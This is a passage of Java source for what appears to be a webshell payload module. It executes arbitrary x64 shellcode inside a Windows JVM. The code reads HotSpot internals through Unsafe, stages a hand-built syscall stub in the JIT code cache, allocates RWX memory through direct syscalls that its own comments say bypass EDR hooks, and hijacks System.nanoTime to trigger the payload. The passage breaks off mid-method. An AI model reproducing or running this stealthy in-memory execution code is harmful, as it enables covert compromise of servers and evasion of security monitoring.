package shells.payloads.java.modules;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.io.PrintStream;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Map;

/**
 * JVM shellcode executor (2026-11-28, JDK 6-17 HotSpot / Windows x64).
 *
 * Executes arbitrary x64 shellcode INSIDE the JVM process with:
 *   - no DLL dropped, no JNA, no JNI, no new thread, no new process
 *   - no kernel32!VirtualAlloc / ntdll export call: memory is obtained via a DIRECT syscall
 *     (HellsGate-style SSN read from ntdll's own stubs), so EDR user-mode hooks on ntdll are bypassed
 *
 * Chain:
 *   1. Thread.eetop -> JavaThread* ; JavaThread vtable -> walk down 64KB-aligned pages to jvm.dll MZ base
 *   2. jvm.dll exports gHotSpotVMStructs (HotSpot's own field-offset table) -> authoritative offsets for
 *      java_lang_Class._klass_offset, InstanceKlass._methods, Method._from_compiled_entry/_from_interpreted_entry,
 *      CodeCache bounds. Works for every HotSpot build 6-17 without hard-coded offsets.
 *   3. JIT a carrier method whose body is a long run of movabs imm64 constants; the compiled nmethod (inside the
 *      RWX CodeCache) starts with a 64-bit marker -> a known RWX address to stage the trampoline in. The write stays
 *      inside the nmethod's code section (codeEndOf()) and the original bytes are restored afterwards, so the JVM
 *      stays healthy and the module is re-runnable.
 *   4. kernel32 IAT (via jvm.dll imports) -> kernel32 base -> kernel32 IAT -> ntdll base -> ntdll export table
 *      -> read stubs "4c 8b d1 b8 <SSN>" for NtAllocateVirtualMemory / NtCreateFile / NtReadFile / NtClose
 *   5. Two stages. Stage 1 (148 B in the CodeCache): direct syscall NtAllocateVirtualMemory(RWX), copy [stage 2][payload]
 *      in, jmp. Stage 2 (keystone-assembled, in the RWX page): redirect the process std handles to a DELETE_ON_CLOSE temp
 *      file (direct NtCreateFile), call the payload as a normal Win64 function (rcx = params*, rdx = &outBuf), restore the
 *      handles, NtReadFile the captured stdout/stderr back, return the payload's rax to the JNI caller.
 *      Trigger: hijack System.nanoTime's _from_compiled_entry/_from_interpreted_entry and call the method through a fresh
 *      NativeMethodAccessorImpl (JNI invoke0 -> JavaCalls::call -> call stub -> entry): that path takes rax as the result
 *      after the bare `ret`, and the JIT cannot inline it. (Method.invoke would "inflate" into a bytecode accessor after
 *      15 calls, whose interpreted invokestatic uses a different return convention.) Restore entries and carrier code.
 *   6. Output ("回显"): "----- stdout -----" (what an in-memory EXE / Donut module prints), "----- out -----" (what
 *      shellcode wrote into the {u64 cap; u64 len; u8 data[]} buffer it was handed in rdx), first line returned=<rax>.
 *
 * Two VM layouts are handled:
 *   - JDK 6/7  "oop mode":    metadata lives in the heap (klassOop / methodOopDesc / constMethodOopDesc ...),
 *                             references inside objects are compressed oops (Universe::_narrow_oop base/shift)
 *   - JDK 8-17 "meta mode":   metadata is Metaspace C++ objects (InstanceKlass / Method / ConstMethod ...)
 * Method* lookup: JDK 6-8 via java.lang.reflect.Method.slot; JDK 9+ by decoding ConstMethod -> ConstantPool -> Symbol
 * (no reflective access to java.lang internals on 9+, so no "illegal reflective access" warnings).
 *
 * Module contract (GSL5 payload.run()): setSession(Map) receives params, getModuleName() names it,
 * execute() returns bytes. Params: shellcode (byte[] or hex string) OR cmd (whoami|dir|type|ps|env) + arg, api (names for the
 * payload), debug ("1" = append step log), capture ("0" = do not redirect stdout/stderr), raw ("1" = allow printable ASCII).
 */
public class JvmShellcodeModule {

    private Map parameterMap;
    private static final long MARKER = 0x4142434445464748L;          // "ABCDEFGH"
    private static volatile long sink;

    // marker carrier: every constant is a distinct imm64 that does not fit imm32, so the compiled body is a long run of
    // movabs instructions. MARKER is materialised first (right behind the entry); the code that follows is dead space we
    // overwrite with the trampoline. The body must stay inside the nmethod's CODE section (see codeEndOf()).
    private static long carrier(long x) {
        long r = x ^ MARKER;
        r = r * 0x100000001B3L + 0x1122334455667788L;
        r ^= 0x7A3B9C1D5E2F4061L; r += 0x0F1E2D3C4B5A6978L; r *= 0x6D5C4B3A291807F6L; r -= 0x13579BDF2468ACE0L;
        r ^= 0x5A5A5A5A5A5A5A5AL; r += 0x3C3C3C3C3C3C3C3CL; r *= 0x7E7E7E7E7E7E7E7EL; r -= 0x1919191919191919L;
        r ^= 0x2468ACE013579BDFL; r += 0x0BADF00DDEADBEEFL; r *= 0xCAFEBABEDEADC0DEL; r -= 0x1234567890ABCDEFL;
        r ^= 0x0FEDCBA987654321L; r += 0x5555555555555555L; r *= 0x3333333333333333L; r -= 0x7777777777777777L;
        r ^= 0x6666666666666666L; r += 0x2222222222222222L; r *= 0x4444444444444444L; r -= 0x8888888888888888L;
        return r ^ 0x1111111111111111L;
    }

    public void setSession(Map session) { this.parameterMap = session; }
    public void setServletRequest(Object o) { }
    public String getModuleName() { return "jvmShellcode"; }

    /** shellcode param: raw bytes, or hex TEXT (String or byte[]: "48 c7 c0 37 13 00 00 c3", "0x48,0xc7,...", "48c7c037",
     *  "\x48\xc7"). Binary payloads that are not pure hex text are used as-is. */
    private byte[] getBytes(String k) {
        if (this.parameterMap == null) return null;
        Object v = this.parameterMap.get(k);
        byte[] b;
        if (v instanceof byte[]) b = (byte[]) v;
        else if (v instanceof String) { try { b = ((String) v).getBytes("ISO-8859-1"); } catch (Exception e) { b = null; } }
        else b = null;
        if (b == null || b.length == 0) return null;
        byte[] h = unhex(b);
        if (h != null) return h;
        if (this.parameterMap.get("raw") == null) {                          // opt-in for printable (alnum) shellcode
            boolean text = true;
            for (int i = 0; i < b.length && text; i++) { int c = b[i] & 0xFF; if (c < 0x20 || c > 0x7E) text = false; }
            if (text) throw new IllegalArgumentException("shellcode: input is plain text, not hex or binary (add raw=1 to force)");
        }
        return b;
    }
    /** decode ASCII hex text; null unless the WHOLE input is hex digits / separators with even-sized tokens. Hex-LIKE but
     *  malformed input (odd token, stray x) throws: executing the ASCII text would only crash the JVM. */
    private static byte[] unhex(byte[] raw) {
        int n = raw.length;
        if (n < 2) return null;
        StringBuilder sb = new StringBuilder(n);
        for (int i = 0; i < n; i++) {
            int c = raw[i] & 0xFF;
            if (c >= 0x80) return null;                                      // binary payload
            if (c == 'x' || c == 'X') {                                      // "0x48" / "\x48" prefixes
                char prev = i > 0 ? (char) (raw[i - 1] & 0xFF) : 0;
                if (prev == '0') { if (sb.length() > 0) sb.setLength(sb.length() - 1); sb.append(' '); continue; }
                if (prev == '\\') { sb.append(' '); continue; }
                throw new IllegalArgumentException("shellcode: malformed hex text (stray x)");
            }
            if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) { sb.append((char) c); continue; }
            if (c == ' ' || c == '\t' || c == '\n' || c == '\r' || c == ',' || c == ';' || c == ':' || c == '\\' || c == '[' || c == ']') { sb.append(' '); continue; }
            return null;                                                     // e.g. alnum shellcode / text: not hex text
        }
        java.util.StringTokenizer st = new java.util.StringTokenizer(sb.toString());
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        while (st.hasMoreTokens()) {
            String t = st.nextToken();
            if (t.length() % 2 != 0) throw new IllegalArgumentException("shellcode: malformed hex text (odd token '" + t + "')");
            for (int i = 0; i < t.length(); i += 2) b.write(Integer.parseInt(t.substring(i, i + 2), 16));
        }
        return b.size() > 0 ? b.toByteArray() : null;
    }
    private String getString(String k) {
        if (this.parameterMap == null) return null;
        Object v = this.parameterMap.get(k);
        if (v == null) return null;
        if (v instanceof byte[]) return new String((byte[]) v);
        return String.valueOf(v);
    }

    // ---------------- Unsafe access (reflection: no compile-time dependency on sun.misc) ----------------
    private Class<?> UC; private Object U;
    private Method mGetLong, mGetLongO, mPutLong, mGetInt, mGetIntO, mGetByte, mPutByte, mGetShort, mAlloc, mFree, mFieldOffset;
    private void initUnsafe() throws Exception {
        try { UC = Class.forName("sun.misc.Unsafe"); } catch (ClassNotFoundException e) { UC = Class.forName("jdk.internal.misc.Unsafe"); }
        Field uf = UC.getDeclaredField("theUnsafe"); uf.setAccessible(true); U = uf.get(null);
        mGetLong = UC.getMethod("getLong", long.class); mGetLongO = UC.getMethod("getLong", Object.class, long.class); mPutLong = UC.getMethod("putLong", long.class, long.class);
        mGetInt = UC.getMethod("getInt", long.class); mGetIntO = UC.getMethod("getInt", Object.class, long.class);
        mGetByte = UC.getMethod("getByte", long.class); mPutByte = UC.getMethod("putByte", long.class, byte.class); mGetShort = UC.getMethod("getShort", long.class);
        mAlloc = UC.getMethod("allocateMemory", long.class); mFree = UC.getMethod("freeMemory", long.class); mFieldOffset = UC.getMethod("objectFieldOffset", Field.class);
    }
    private long gl(long a) throws Exception { return ((Long) mGetLong.invoke(U, Long.valueOf(a))).longValue(); }
    private long gLO(Object o, long off) throws Exception { return ((Long) mGetLongO.invoke(U, new Object[]{o, Long.valueOf(off)})).longValue(); }
    private void pl(long a, long v) throws Exception { mPutLong.invoke(U, new Object[]{Long.valueOf(a), Long.valueOf(v)}); }
    private int gi(long a) throws Exception { return ((Integer) mGetInt.invoke(U, Long.valueOf(a))).intValue(); }
    private int gIO(Object o, long off) throws Exception { return ((Integer) mGetIntO.invoke(U, new Object[]{o, Long.valueOf(off)})).intValue(); }
    private int gb(long a) throws Exception { return ((Byte) mGetByte.invoke(U, Long.valueOf(a))).byteValue() & 0xFF; }
    private void pb(long a, int v) throws Exception { mPutByte.invoke(U, new Object[]{Long.valueOf(a), Byte.valueOf((byte) v)}); }
    private int gs(long a) throws Exception { return ((Short) mGetShort.invoke(U, Long.valueOf(a))).shortValue() & 0xFFFF; }
    private static long u32(int v) { return ((long) v) & 0xFFFFFFFFL; }

    // ---------------- gHotSpotVMStructs ----------------
    private long tbl, stride, cIs, cOff, cAddr;
    /** entry lookup. Layout (stride 48 on 6-17 Zulu, 9+ exports the stride): +0 typeName*, +8 fieldName*,
     *  +0x10 typeString*, +0x18 isStatic(int), +0x20 offset, +0x28 address. Static fields carry their ADDRESS. */
    private long vmStruct(String type, String field) throws Exception {
        for (long e = tbl; ; e += stride) {
            long tn = gl(e); if (tn == 0) break;
            if (!nameEq(tn, type)) continue;
            if (!nameEq(gl(e + 8), field)) continue;
            int isStatic = gi(e + cIs);
            return gl(e + (isStatic != 0 ? cAddr : cOff));
        }
        return -1;                                  // not in table (0 is a legal field offset!)
    }
    private long vmStructReq(String type, String field) throws Exception {
        long v = vmStruct(type, field);
        if (v < 0) throw new IllegalStateException("VMStructs: no " + type + "::" + field);
        return v;
    }
    /** address of a static (int) table variable -> its value */
    private long staticInt(String type, String field) throws Exception { return u32(gi(vmStructReq(type, field))); }
    private boolean nameEq(long p, String s) throws Exception {
        int n = s.length();
        for (int i = 0; i < n; i++) if (gb(p + i) != s.charAt(i)) return false;
        return gb(p + n) == 0;
    }

    // ---------------- VM layout state ----------------
    private boolean oop, comp;                 // oop mode (JDK 6/7) / compressed oops
    private long nb; private int ns;           // narrow oop base / shift
    private String IK, MO, CM;                 // type names in the table
    private long klassOff, methodsOff, fCE, fIE, fCode, fCM, nameIdxOff, cpOff, symLenOff, symBodyOff;
    private long methodsArr; private int methodsLen;

    private long decode(long narrow) { return nb + (narrow << ns); }
    private long k32Base;
    /** java.lang.Class -> Klass. Meta mode: the hidden field holds the wide Klass*. Oop mode (JDK 6/7): it is a narrow
     *  klassOop reference; the Klass part (vtable + instanceKlass fields) starts after the 16-byte oop header. */
    private long klassOf(Class<?> c) throws Exception {
        if (oop) return (comp ? decode(u32(gIO(c, klassOff))) : gLO(c, klassOff)) + 16;
        return gLO(c, klassOff);
    }
    private void loadMethods(long ik) throws Exception {
        if (oop) {
            // instanceKlass::_methods is a C++ member (wide objArrayOop*); the array's elements are narrow oops when compressed
            methodsArr = gl(ik + methodsOff);
            methodsLen = gi(methodsArr + (comp ? 12 : 16));
        } else {
            methodsArr = gl(ik + methodsOff);                                              // Array<Method*>*
            methodsLen = gi(methodsArr);
        }
    }
    private long methodAt(int i) throws Exception {
        if (oop) return comp ? decode(u32(gi(methodsArr + 16 + 4 * i))) : gl(methodsArr + 24 + 8 * i);
        return gl(methodsArr + 8 + 8 * i);
    }

    // ---------------- main ----------------
    public byte[] execute() {
        ByteArrayOutputStream log = new ByteArrayOutputStream();
        try {
            byte[] r = execute0(log);
            // early-return paths: attach the debug log so failures are diagnosable
            if (dbg && !(r.length > 9 && r[0] == 'r' && r[1] == 'e' && r[2] == 't')) {
                ByteArrayOutputStream b = new ByteArrayOutputStream(); b.write(r); b.write(log.toByteArray()); return b.toByteArray();
            }
            return r;
        } catch (Throwable t) {
            ByteArrayOutputStream b = new ByteArrayOutputStream();
            PrintStream ps = new PrintStream(b);
            ps.print(new String(log.toByteArray())); t.printStackTrace(ps); ps.flush();
            return b.toByteArray();
        }
    }

    private boolean dbg; private ByteArrayOutputStream dbgSink;
    private void dbgLog(String s) { if (dbg && dbgSink != null) log(dbgSink, s); }
    private void log(ByteArrayOutputStream l, String s) { if (dbg) { try { l.write(("[dbg] " + s + "\n").getBytes("UTF-8")); } catch (Exception e) { } } }

    private byte[] execute0(ByteArrayOutputStream log) throws Exception {
        // ---- isolation mode: run in a sacrificial CHILD JVM (parent/web process never executes the payload) ----
        // childjar = the bundled runner jar (ChildRunner + this class). A fault/ExitProcess in the shellcode only
        // takes down the child. See executeInChildJvm().
        Object childJar = this.parameterMap == null ? null : this.parameterMap.get("childjar");
        if (childJar instanceof byte[]) {
            dbg = getString("debug") != null; dbgSink = log;
            if (!System.getProperty("os.name", "").toLowerCase().contains("win")) return "Windows only".getBytes();
            if (!"64".equals(System.getProperty("sun.arch.data.model"))) return "x64 only".getBytes();
            return executeInChildJvm((byte[]) childJar, log);
        }
        byte[] shellcode = null;
        String apiList = getString("api");
        String cmd = getString("cmd");
        if (cmd != null && cmd.trim().length() > 0) {                 // arbitrary in-process shellcode: cmd = "sc <hex>"
            cmd = cmd.trim();
            if (!cmd.toLowerCase().startsWith("sc ")) return ("unknown cmd '" + cmd + "': only 'sc <hex>' (or pass the shellcode param)").getBytes();
            shellcode = hexBytes(cmd.substring(3).trim());
            if (shellcode == null || shellcode.length == 0) return "sc: empty/invalid shellcode".getBytes();
            if (apiList == null) apiList = "";
        }
        if (shellcode == null) {
            try { shellcode = getBytes("shellcode"); } catch (IllegalArgumentException e) { return e.getMessage().getBytes(); }
            if (shellcode == null || shellcode.length == 0) return "Missing shellcode or cmd".getBytes();
        }
        if (!System.getProperty("os.name", "").toLowerCase().contains("win")) return "Windows only".getBytes();
        if (!"64".equals(System.getProperty("sun.arch.data.model"))) return "x64 only".getBytes();
        dbg = getString("debug") != null; dbgSink = log;
        String lookup = getString("lookup"); boolean forceSymbol = "symbol".equals(lookup), forceSlot = "slot".equals(lookup);
        Object rawV = this.parameterMap.get("shellcode");
        boolean hexIn = rawV != null && shellcode != null && shellcode != rawV;              // getBytes() only allocates when it decoded hex text


        log(log, "start: initUnsafe");
        initUnsafe();
        synchronized (JvmShellcodeModule.class) {       // one patch window at a time (nmethod + System.nanoTime entries)
        openBase();
        try {
            // 1. JavaThread* and jvm.dll base
            Field eetopF = Thread.class.getDeclaredField("eetop"); eetopF.setAccessible(true);
            long eetopOff = ((Long) mFieldOffset.invoke(U, eetopF)).longValue();
            long jt = gLO(Thread.currentThread(), eetopOff);
            long vtable = gl(jt);
            long codePtr = gl(vtable);
            long page = codePtr & ~0xFFFFL, jvm = 0;
            for (int i = 0; i < 512; i++, page -= 0x10000L) {
                if (gb(page) == 'M' && gb(page + 1) == 'Z') { jvm = page; break; }
            }
            log(log, "jt=0x" + Long.toHexString(jt) + " jvm=0x" + Long.toHexString(jvm));
            if (jvm == 0) return "jvm.dll base not found".getBytes();

            if (dbg) System.err.println("[dbg] T1 jvm base ok");
            // 2. VMStructs table + entry layout
            String dll = System.getProperty("java.home") + "/bin/server/jvm.dll";
            tbl = gl(jvm + peExportFile(dll, "gHotSpotVMStructs"));
            stride = 48; cIs = 24; cOff = 32; cAddr = 40;
            long sr = peExportFileOrNull(dll, "gHotSpotVMStructEntryArrayStride");
            if (sr >= 0) {
                stride = u32(gi(jvm + sr));
                cIs = u32(gi(jvm + peExportFile(dll, "gHotSpotVMStructEntryIsStaticOffset")));
                cOff = u32(gi(jvm + peExportFile(dll, "gHotSpotVMStructEntryOffsetOffset")));
                cAddr = u32(gi(jvm + peExportFile(dll, "gHotSpotVMStructEntryAddressOffset")));
            }
            // sanity: the first entry must be oopDesc::_mark or similar readable type name
            if (gb(gl(tbl)) == 0) return "VMStructs table unreadable".getBytes();

            // 3. layout mode + offsets
            methodsOff = vmStruct("InstanceKlass", "_methods");
            IK = "InstanceKlass"; MO = "Method"; CM = "ConstMethod";
            if (methodsOff < 0) { methodsOff = vmStruct("instanceKlass", "_methods"); if (methodsOff >= 0) { oop = true; IK = "instanceKlass"; MO = "methodOopDesc"; CM = "constMethodOopDesc"; } }
            if (methodsOff < 0) return "InstanceKlass::_methods not in table".getBytes();
            klassOff = staticInt("java_lang_Class", "_klass_offset");
            fCE = vmStructReq(MO, "_from_compiled_entry"); fIE = vmStructReq(MO, "_from_interpreted_entry");
            fCode = vmStructReq(MO, "_code"); fCM = vmStructReq(MO, "_constMethod");
            if (oop) {
                long b = vmStruct("Universe", "_narrow_oop._base"), s = vmStruct("Universe", "_narrow_oop._shift");
                nb = b >= 0 ? gl(b) : 0; ns = s >= 0 ? gi(s) : 0; comp = (nb != 0 || ns != 0);
            }
            nameIdxOff = vmStruct(CM, "_name_index"); cpOff = vmStruct(CM, "_constants");
            cpLenOff = vmStruct("ConstantPool", "_length"); tagsOff = vmStruct("ConstantPool", "_tags");
            symLenOff = vmStruct("Symbol", "_length"); symBodyOff = vmStruct("Symbol", "_body");
            if (symLenOff < 0) { symLenOff = vmStruct("Symbol", "_length_and_refcount"); symLenHigh = symLenOff >= 0; }   // JDK 12-14: length in the HIGH u16
            log(log, "mode=" + (oop ? "oop" : "meta") + " comp=" + comp + " nb=0x" + Long.toHexString(nb) + " ns=" + ns + " stride=" + stride
                    + " klassOff=" + klassOff + " methodsOff=0x" + Long.toHexString(methodsOff) + " fCE=" + fCE + " fIE=" + fIE + " fCode=" + fCode
                    + " nameIdx=" + nameIdxOff + " cpOff=" + cpOff + " symLen=" + symLenOff + " symBody=" + symBodyOff + " cpLen=" + cpLenOff + " tags=" + tagsOff);

            // CodeCache bounds. JDK 6-8: CodeCache::_heap -> CodeHeap* -> VirtualSpace{_low,+0x10;_high,+0x18}
            // JDK 9+: CodeCache::_low_bound / _high_bound are plain static addresses.
            long codeLo, codeHi;
            long lb = vmStruct("CodeCache", "_low_bound");
            if (lb >= 0) {
                codeLo = gl(lb); codeHi = gl(vmStructReq("CodeCache", "_high_bound"));
            } else {
                long codeHeap = gl(vmStructReq("CodeCache", "_heap"));
                long vsl = vmStruct("VirtualSpace", "_low"), vsh = vmStruct("VirtualSpace", "_high");
                if (vsl < 0 || vsh < 0) { vsl = 16; vsh = 24; }
                codeLo = gl(codeHeap + vsl); codeHi = gl(codeHeap + vsh);
            }
            log(log, "codeCache=0x" + Long.toHexString(codeLo) + "..0x" + Long.toHexString(codeHi));

            if (dbg) System.err.println("[dbg] T2 offsets ok");
            // 4. JIT the carrier and find the marker inside its nmethod (RWX)
            log(log, "warmup begin");
            long v = 0; for (int i = 0; i < 400000; i++) v += carrier(i); sink = v;
            log(log, "warmup done");
            long ikCarrier = klassOf(JvmShellcodeModule.class);
            long ikVt = gl(ikCarrier);                                   // Klass vtable (oop mode: ikCarrier is already the Klass part)
            log(log, "carrier ik=0x" + Long.toHexString(ikCarrier) + " vtable=0x" + Long.toHexString(ikVt) + " inJvm=" + (ikVt >= jvm));
            if (!(ikVt >= jvm && ikVt < jvm + 0x8000000L)) return "carrier Klass not resolved (vtable outside jvm.dll)".getBytes();
            loadMethods(ikCarrier);
            long carrierMethod = findMethod(JvmShellcodeModule.class.getDeclaredMethod("carrier", long.class), ikCarrier, "carrier", log, forceSymbol, forceSlot);
            if (carrierMethod == 0) return "carrier Method* not found".getBytes();

            if (dbg) System.err.println("[dbg] T3 carrier ok");
            // 5. syscall numbers, read from ntdll's own stubs and then invoked by number (never through an export)
            long ntdll = findNtdll(jvm);
            long ssnAlloc = readSsn(ntdll, "NtAllocateVirtualMemory");
            long ssnCreate = readSsn(ntdll, "NtCreateFile");
            long ssnRead = readSsn(ntdll, "NtReadFile");
            long ssnClose = readSsn(ntdll, "NtClose");
            log(log, "ntdll=0x" + Long.toHexString(ntdll) + " ssnAlloc=0x" + Long.toHexString(ssnAlloc) + " ssnCreate=0x" + Long.toHexString(ssnCreate)
                    + " ssnRead=0x" + Long.toHexString(ssnRead) + " ssnClose=0x" + Long.toHexString(ssnClose));

            // 6. RWX image = [stage 2 stub][payload]. Stage 2 (assembled with keystone, STAGE2_HEX) redirects the process std
            //    handles to a DELETE_ON_CLOSE temp file (direct NtCreateFile), calls the payload as a normal Win64 function
            //    (rcx = params*, rdx = &outBuf), restores the handles, reads the file back with NtReadFile and returns the
            //    payload's rax to the JNI caller. Output channels: stdout/stderr of the payload, and outBuf {cap,len,data}.
            if (dbg) System.err.println("[dbg] T4 ntdll ok");
            boolean capture = !"0".equals(getString("capture"));
            byte[] stage2 = buildStage2(ssnCreate, ssnRead, ssnClose);
            long total = stage2.length + shellcode.length;
            long size = ((total + 0xFFF) / 0x1000) * 0x1000;
            long image = alloc(total + 16);
            for (int i = 0; i < stage2.length; i++) pb(image + i, stage2[i]);
            for (int i = 0; i < shellcode.length; i++) pb(image + stage2.length + i, shellcode[i]);
            long outCap = 1 << 20, fileCap = 4 << 20;
            long outBuf = alloc(outCap + 16); pl(outBuf, outCap); pl(outBuf + 8, 0);     // {u64 cap; u64 len; u8 data[]}
            long fileBuf = alloc(fileCap);
            long params = alloc(0xB0);
            for (int i = 0; i < 0xB0; i += 8) pl(params + i, 0);
            pl(params + 0x00, outBuf); pl(params + 0x38, fileBuf); pl(params + 0x40, fileCap);
            if (capture) { long oa = buildTempFileAttributes(); pl(params + 0x08, oa); }
            // fault containment: hand stage 2 the ntdll VEH entry points + the RWX image size so a faulting payload
            // (bad shellcode) is turned into an error return instead of killing the JVM
            String sysdir = System.getenv("SystemRoot") + "/System32/";
            try { pl(params + 0x90, ntdll + peExportFile(sysdir + "ntdll.dll", "RtlAddVectoredExceptionHandler")); } catch (IllegalStateException e) { log(log, "veh add unresolved"); }
            try { pl(params + 0x98, ntdll + peExportFile(sysdir + "ntdll.dll", "RtlRemoveVectoredExceptionHandler")); } catch (IllegalStateException e) { log(log, "veh remove unresolved"); }
            pl(params + 0xA0, size);
            if (dbg) System.err.println("[dbg] veh add=0x" + Long.toHexString(gl(params + 0x90)) + " rm=0x" + Long.toHexString(gl(params + 0x98)) + " size=0x" + Long.toHexString(size));
            // optional `api` param: "GetStdHandle,WriteFile,ntdll!NtClose" -> a table of resolved addresses handed to the
            // payload at params+0x10 (count at +0x18), so shellcode can call Windows APIs without walking the PEB itself
            String arg = getString("arg");                                     // UTF-16 argument -> params+0x20
            if (arg != null && arg.length() > 0) { long argBuf = buildUtf16(arg); pl(params + 0x20, argBuf); }
            String api = apiList;
            if (api != null && api.trim().length() > 0) {
                long table = alloc(64 * 8 + 8); int n = 0;
                java.util.StringTokenizer st = new java.util.StringTokenizer(api, ",; \t\n");
                while (st.hasMoreTokens() && n < 64) {
                    String spec = st.nextToken().trim(); String mod = "kernel32", fn = spec;
                    int i = spec.indexOf('!'); if (i > 0) { mod = spec.substring(0, i); fn = spec.substring(i + 1); }
                    long base; String path;
                    if (mod.equalsIgnoreCase("ntdll")) { base = ntdll; path = sysdir + "ntdll.dll"; }
                    else { base = k32Base; path = sysdir + mod.toLowerCase() + ".dll"; }
                    try { long fa = base + peExportFile(path, fn); pl(table + 8L * n, fa); if (dbg) System.err.println("[dbg] api " + spec + " = 0x" + Long.toHexString(fa)); n++; } catch (IllegalStateException e) { log(log, "api not found: " + spec); }
                }
                pl(params + 0x10, table); pl(params + 0x18, n);
                log(log, "api table: " + n + " entries");
            }

            if (dbg) System.err.println("[dbg] T5 image ok");
            // stage 1 (CodeCache, 148 B): NtAllocateVirtualMemory(RWX) ; copy image ; restore rsp/r15 ; jmp Base with rax = params
            ByteArrayOutputStream c = new ByteArrayOutputStream();
            // r15 is HotSpot's thread register on x64 and callee-saved by the Win64 ABI: keep the original rsp on the
            // STACK (push r15), never in a register that survives the jump (clobbering r15 crashed Tomcat's compiled code).
            emit(c, 0x41, 0x57);                                               // push r15               (save callee-saved r15)
            emit(c, 0x49, 0x89, 0xE7);                                         // mov r15, rsp          (scratch: saved slot address)
            emit(c, 0x48, 0x83, 0xE4, 0xF0);                                   // and rsp, -16
            emit(c, 0x48, 0x83, 0xEC, 0x58);                                   // sub rsp,0x58
            emit(c, 0x48, 0xC7, 0x44, 0x24, 0x28, 0x00, 0x30, 0x00, 0x00);   // [rsp+0x28] arg5 = MEM_COMMIT|MEM_RESERVE
            emit(c, 0x48, 0xC7, 0x44, 0x24, 0x30, 0x40, 0x00, 0x00, 0x00);   // [rsp+0x30] arg6 = PAGE_EXECUTE_READWRITE
            emit(c, 0x48, 0xC7, 0x44, 0x24, 0x40, 0x00, 0x00, 0x00, 0x00);   // *Base = 0
            emit(c, 0x48, 0xB8); emitLe(c, size); emit(c, 0x48, 0x89, 0x44, 0x24, 0x48); // *RegionSize = size
            emit(c, 0x48, 0x8D, 0x54, 0x24, 0x40);                             // rdx = &Base
            emit(c, 0x4D, 0x31, 0xC0);                                         // r8 = ZeroBits = 0
            emit(c, 0x4C, 0x8D, 0x4C, 0x24, 0x48);                             // r9 = &RegionSize
            emit(c, 0x48, 0xB9); emitLe(c, -1L);                               // rcx = NtCurrentProcess
            emit(c, 0x49, 0x89, 0xCA);                                         // r10 = rcx
            emit(c, 0xB8, (int) (ssnAlloc & 0xFF), (int) ((ssnAlloc >> 8) & 0xFF), (int) ((ssnAlloc >> 16) & 0xFF), (int) ((ssnAlloc >> 24) & 0xFF));
            emit(c, 0x0F, 0x05);                                               // syscall  -> rax = status
            emit(c, 0x48, 0x85, 0xC0);                                         // test rax,rax
            emit(c, 0x75); int jzPos = c.size(); emit(c, 0x00);                // jnz +disp (patched)
            emit(c, 0x48, 0x8B, 0x7C, 0x24, 0x40);                             // rdi = Base
            emit(c, 0x48, 0xBE); emitLe(c, image);                             // movabs rsi, image
            emit(c, 0x48, 0xB9); emitLe(c, total);                             // rcx = total
            emit(c, 0xF3, 0xA4);                                               // rep movsb
            emit(c, 0x48, 0x8B, 0x7C, 0x24, 0x40);                             // rdi = Base (stage 2 entry)
            emit(c, 0x48, 0xB8); emitLe(c, params);                            // movabs rax, params
            emit(c, 0x4C, 0x89, 0xFC);                                         // mov rsp, r15          (back to the saved r15 slot)
            emit(c, 0x41, 0x5F);                                               // pop r15               (restore)
            emit(c, 0xFF, 0xE7);                                               // jmp rdi
            int failPos = c.size();
            emit(c, 0x4C, 0x89, 0xFC, 0x41, 0x5F, 0xC3);                      // fail: mov rsp,r15 ; pop r15 ; ret
            byte[] code = c.toByteArray();
            code[jzPos] = (byte) (failPos - (jzPos + 1));

            // 6b. locate the marker inside the carrier's compiled code and stage stage 1 there. The C2 nmethod must be
            //     big enough (C1's may not be): wait for it, but never write past the nmethod's code section.
            if (dbg) System.err.println("[dbg] T6 stage1 built");
            long markerAddr = 0, codeEnd = 0;
            for (int attempt = 0; attempt < 100; attempt++) {
                markerAddr = findMarker(carrierMethod, codeHi, log);
                codeEnd = markerAddr == 0 ? 0 : codeEndOf(gl(carrierMethod + fCode));
                if (markerAddr != 0 && codeEnd - markerAddr >= code.length + 8) break;
                markerAddr = 0;
                try { Thread.sleep(10L); } catch (InterruptedException e) { break; }
            }
            log(log, "carrier Method*=0x" + Long.toHexString(carrierMethod) + " marker=0x" + Long.toHexString(markerAddr) + " codeEnd=0x" + Long.toHexString(codeEnd) + " stage1=" + code.length + " stage2=" + stage2.length);
            if (markerAddr == 0 || markerAddr < codeLo || markerAddr >= codeHi) return "marker not found / carrier nmethod too small".getBytes();
            byte[] orig = new byte[code.length];                         // keep the carrier's compiled body: the module is re-runnable
            for (int i = 0; i < code.length; i++) { orig[i] = (byte) gb(markerAddr + i); }
            for (int i = 0; i < code.length; i++) pb(markerAddr + i, code[i]);

            if (dbg) System.err.println("[dbg] T7 trampoline written");
            // 7. hijack System.nanoTime and trigger through a FRESH NativeMethodAccessorImpl (JNI invoke0 -> JavaCalls::call
            //    -> call_stub -> _from_interpreted_entry). The shellcode returns with a bare `ret`, which only matches the
            //    call-stub convention; after 15 invocations Method.invoke would "inflate" into a bytecode accessor whose
            //    interpreted invokestatic expects the interpreter's return convention (and would corrupt the frame).
            //    Everything after the trampoline write is guarded: the carrier's code MUST go back, whatever happens.
            Object ret = null; long nano = 0, oCE = 0, oIE = 0; boolean hijacked = false;
            try {
                long ikSys = klassOf(System.class);
                Method nm = System.class.getMethod("nanoTime");
                log(log, "trampoline written; locating nanoTime");
                loadMethods(ikSys);
                nano = findMethod(nm, ikSys, "nanoTime", log, forceSymbol, forceSlot);
                if (nano == 0) return "nanoTime Method* not found".getBytes();
                oCE = gl(nano + fCE); oIE = gl(nano + fIE);
                log(log, "nanoTime Method*=0x" + Long.toHexString(nano) + " fce=0x" + Long.toHexString(oCE) + " fie=0x" + Long.toHexString(oIE));
                Object acc = newNativeAccessor(nm, log);
                Method accInvoke = accessorInvoke(acc);
                pl(nano + fCE, markerAddr); pl(nano + fIE, markerAddr); hijacked = true;
                log(log, "entries hijacked, invoking via " + acc.getClass().getName() + " params=0x" + Long.toHexString(params));
                if (dbg) System.err.println("[dbg] params=0x" + Long.toHexString(params) + " out=0x" + Long.toHexString(outBuf));
                ret = accInvoke.invoke(acc, new Object[]{null, new Object[0]});
            } finally {
